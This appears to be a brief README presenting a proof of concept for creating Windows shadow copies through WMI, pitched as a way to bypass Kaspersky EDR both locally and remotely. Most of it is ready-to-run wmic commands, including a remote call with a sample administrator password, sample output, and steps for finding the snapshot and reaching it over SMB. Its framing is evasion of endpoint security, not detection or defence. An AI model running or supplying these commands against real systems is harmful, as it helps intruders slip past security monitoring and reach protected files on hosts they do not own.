# Just a simple POC to create a shadow copy using WMI
The technique used to bypass Kaspersky EDR (maybe more) worked against Windows Server and Workstation and could be abused remotely and locally.

You can also use it using lolbins :)

## local
```
wmic  /NAMESPACE:\\root\cimv2 PATH Win32_ShadowCopy call create volume="C:\"
```

## remote
```
wmic /node:<ip of the target> /user:<username>@<domain> /password:<pass> NAMESPACE:\\root\cimv2 PATH Win32_ShadowCopy call create volume="C:\"
wmic /node:192.168.1.16 /user:Administrator@Jordan.local /password:NewPassword123 /NAMESPACE:\\root\cimv2 PATH Win32_ShadowCopy call create volume="C:\"
instance of __PARAMETERS
{
        ReturnValue = 0;
        ShadowID = "{B5543CF3-C6B5-408D-A628-E6ECB1847964}";
};
```
### how access it remotely?
First, we need to get the snapshot date.
```
wmic /node:192.168.1.16 /user:Administrator@Jordan.local /password:NewPassword123 /NAMESPACE:\\root\cimv2 PATH Win32_ShadowCopy where "id='{B5543CF3-C6B5-408D-A628-E6ECB1847964}'" GET InstallDate
```
Convert to UTC and access it in this [path format](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb/bffc70f9-b16a-453b-939a-0b6d3c9263af).

[More info](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/legacy/aa394428(v=vs.85))

